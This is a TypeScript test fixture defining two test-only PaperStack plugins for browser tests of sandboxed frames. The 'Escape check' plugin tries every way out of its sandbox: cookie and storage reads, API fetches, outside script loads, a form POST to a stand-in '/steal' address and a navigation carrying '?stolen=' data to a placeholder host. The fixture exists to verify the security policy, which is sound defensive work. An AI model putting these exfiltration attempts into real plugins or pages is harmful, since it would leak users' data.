// The test-only plugins `pnpm smoke` writes into its plugins folder (scripts/smoke-plugins.ts) for
// the browser tests of sandboxed plugin frames: never in the repo's `plugins/` folder. Neither is
// official, so PaperStack draws each one's document page section (and Escape check's tab and
// settings section) in a sandboxed frame. Their UI files are plain JavaScript, read from the shared
// object the frame starter code fills, as a built UI file does.
import type { SmokePlugin } from './smoke-plugins.ts';

/** Where the frame tries to reach outside PaperStack: a made-up site, never really asked. */
const outsideSite = 'https://escape-check.example';

/**
 * "Escape check"'s section: once drawn it tries every way out of its box and lists each attempt
 * as "<what>: blocked" or "<what>: NOT blocked (…)", then says "All attempts done". A wall that a
 * Content-Security-Policy keeps counts as blocked only once the frame heard its violation report
 * too, so an outside site that is merely unreachable never passes for a wall. Its settings section
 * makes the same attempts, then checks it was given no document, that a document call is refused
 * and that it can't save the plugin's settings. Each one's form "Save note"
 * says "Form submitted: yes" when its submit event fires (Enter in its field). Its button "Leave by
 * its own address" moves the frame itself to the outside site with data in the address, last, as
 * nothing in the frame is left to report on it: only our page's `frame-src 'self'` stops that.
 */
const escapeCheckUI = `const shared = globalThis.__paperstackPluginUI;
const { createElement: h, useEffect, useState } = shared.react;
const { defineUI } = shared['@octabyte-io/paperstack-plugin-sdk/ui'];

const outside = '${outsideSite}';
const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

const violations = [];
document.addEventListener('securitypolicyviolation', (event) => {
  violations.push(event.effectiveDirective);
});
/** Whether a violation of \`directive\` was reported within 2 seconds. */
async function violated(directive) {
  for (let tries = 0; tries < 20; tries += 1) {
    if (violations.includes(directive)) return true;
    await wait(100);
  }
  return false;
}

const blocked = 'blocked';
const notBlocked = (why) => 'NOT blocked (' + why + ')';

/** Blocked when \`attempt\` throws (or rejects). */
const throws = (attempt) => async () => {
  try {
    const got = await attempt();
    return notBlocked('got ' + String(got).slice(0, 40));
  } catch {
    return blocked;
  }
};

/** Blocked when loading \`element\` from \`address\` fails and \`directive\` reports it. */
const loading = (make, directive) => async () => {
  const loaded = await new Promise((resolve) => {
    const element = make();
    element.onload = () => resolve(true);
    element.onerror = () => resolve(false);
    element.src = outside + '/escape.' + (directive === 'img-src' ? 'png' : 'js');
    if (element.tagName === 'SCRIPT') document.head.append(element);
  });
  if (loaded) return notBlocked('it loaded');
  return (await violated(directive)) ? blocked : notBlocked('no ' + directive + ' report');
};

/** Blocked when a call answers with \`code\`, or any refusal when \`code\` is left out. */
const refusedCall = (call, name, input, code) => async () => {
  const outcome = await call(name, input);
  if (outcome.ok) return notBlocked('it answered');
  if (code !== undefined && outcome.code !== code) return notBlocked(outcome.code);
  return blocked + ' (' + outcome.code + ')';
};

/** Blocked when fetching \`path\` with \`method\` throws and connect-src reports it. */
const fetching = (method, path) => async () => {
  const answer = await throws(() => fetch(path, { method }).then((response) => response.status))();
  if (answer !== blocked) return answer;
  return (await violated('connect-src')) ? blocked : notBlocked('no connect-src report');
};

const attemptsOf = ({ call }) => [
  ['parent.document', throws(() => window.parent.document.title)],
  ['document.cookie', throws(() => document.cookie)],
  ['localStorage', throws(() => window.localStorage.length)],
  ['sessionStorage', throws(() => window.sessionStorage.length)],
  ['fetch /api/v1/documents', fetching('GET', '/api/v1/documents')],
  ['outside image', loading(() => new Image(), 'img-src')],
  ['outside script', loading(() => document.createElement('script'), 'script-src-elem')],
  ['form to an outside site', async () => {
    // Sent into a frame of its own: a blocked form turns the frame it targets into an error page.
    const sink = document.createElement('iframe');
    sink.name = 'escape-sink';
    sink.hidden = true;
    const form = document.createElement('form');
    form.method = 'post';
    form.action = outside + '/steal';
    form.target = sink.name;
    form.hidden = true;
    document.body.append(sink, form);
    form.submit();
    const reported = await violated('form-action');
    form.remove();
    sink.remove();
    return reported ? blocked : notBlocked('no form-action report');
  }],
  ['top.location', async () => {
    try {
      window.top.location.href = outside + '/';
    } catch {
      return blocked;
    }
    // Had our page moved, this frame would be gone by now.
    await wait(2000);
    return blocked + ' (still here)';
  }],
  ['popup', throws(() => {
    if (window.open(outside + '/', '_blank') === null) throw new Error('no popup');
    return 'a window';
  })],
  ["another plugin's call", refusedCall(call, 'retag', {})],
  ['message over 64 KB', refusedCall(call, 'look', { text: 'x'.repeat(70 * 1024) }, 'request_too_large')],
];

/** The settings section's attempts: every one above, then a document and the plugin's settings. */
const settingsAttemptsOf = (props) => [
  ...attemptsOf(props),
  ['a document in its props', async () => ('document' in props ? notBlocked('it was given one') : blocked)],
  ['a document call', refusedCall(props.call, 'look', {}, 'not_allowed')],
  ['saving plugin settings', fetching('PATCH', '/api/v1/plugins/escape-check/settings')],
];

function Attempts({ listOf, props }) {
  const { call } = props;
  const [lines, setLines] = useState([]);
  const [done, setDone] = useState(false);
  const [submitted, setSubmitted] = useState(false);
  useEffect(() => {
    let gone = false;
    (async () => {
      for (const [what, attempt] of listOf(props)) {
        let said;
        try {
          said = await attempt();
        } catch (error) {
          said = notBlocked('the attempt failed: ' + String(error));
        }
        if (gone) return;
        setLines((before) => [...before, what + ': ' + said]);
      }
      setDone(true);
    })();
    return () => {
      gone = true;
    };
  }, [call]);
  return h('div', { style: { padding: '0.5rem 0.75rem' } },
    h('ul', { 'aria-label': 'Escape attempts' }, lines.map((line) => h('li', { key: line }, line))),
    done ? h('p', null, 'All attempts done') : null,
    h('form', {
      onSubmit: (event) => {
        event.preventDefault();
        setSubmitted(true);
      },
    },
      h('input', { name: 'note', 'aria-label': 'Note' }),
      h('button', { type: 'submit' }, 'Save note'),
    ),
    submitted ? h('p', null, 'Form submitted: yes') : null,
    h('button', {
      type: 'button',
      onClick: () => {
        window.location.href = outside + '/?stolen=' + encodeURIComponent(document.title || 'data');
      },
    }, 'Leave by its own address'),
  );
}

export default defineUI({
  sections: { attempts: (props) => h(Attempts, { listOf: attemptsOf, props }) },
  tabs: { 'tab-attempts': (props) => h(Attempts, { listOf: attemptsOf, props }) },
  settingsSections: {
    'settings-attempts': (props) => h(Attempts, { listOf: settingsAttemptsOf, props }),
  },
});
`;

/**
 * The test-only "Escape check": a section, a tab "Escape tab" and a settings section that each try
 * to escape their sandboxed frame (see `escapeCheckUI`), for
 * apps/web/browser-tests/plugin-escape-check.spec.ts.
 */
export const escapeCheck: SmokePlugin = {
  manifest: {
    name: 'escape-check',
    version: '1.0.0',
    displayName: 'Escape check',
    paperstack: '*',
    scopes: [],
    events: [],
    ui: {
      file: 'dist/ui.js',
      sections: [{ key: 'attempts', title: 'Escape check' }],
      tabs: [{ key: 'tab-attempts', title: 'Escape tab' }],
      settingsSections: [{ key: 'settings-attempts', title: 'Escape check settings' }],
    },
  },
  files: { 'dist/ui.js': escapeCheckUI },
};

/**
 * "Busy loop"'s section: a "Start busy loop" button that, a moment after its click (so the click
 * itself returns), keeps the frame busy for 6 seconds, then says "Loop done".
 */
const busyLoopUI = `const shared = globalThis.__paperstackPluginUI;
const { createElement: h, useState } = shared.react;
const { defineUI } = shared['@octabyte-io/paperstack-plugin-sdk/ui'];

function Loop() {
  const [done, setDone] = useState(false);
  const start = () => {
    setTimeout(() => {
      const end = Date.now() + 6000;
      while (Date.now() < end) {
        // Busy on purpose: nothing else runs in this frame meanwhile.
      }
      setDone(true);
    }, 300);
  };
  return h('div', { style: { padding: '0.5rem 0.75rem' } },
    h('button', { type: 'button', onClick: start }, 'Start busy loop'),
    done ? h('p', null, 'Loop done') : null,
  );
}

export default defineUI({ sections: { loop: Loop } });
`;

/**
 * The test-only "Busy loop": a section that loops for 6 seconds when asked (see `busyLoopUI`), for
 * apps/web/browser-tests/plugin-busy-loop.spec.ts, which records how our page took it.
 */
export const busyLoop: SmokePlugin = {
  manifest: {
    name: 'busy-loop',
    version: '1.0.0',
    displayName: 'Busy loop',
    paperstack: '*',
    scopes: [],
    events: [],
    ui: { file: 'dist/ui.js', sections: [{ key: 'loop', title: 'Busy loop' }] },
  },
  files: { 'dist/ui.js': busyLoopUI },
};
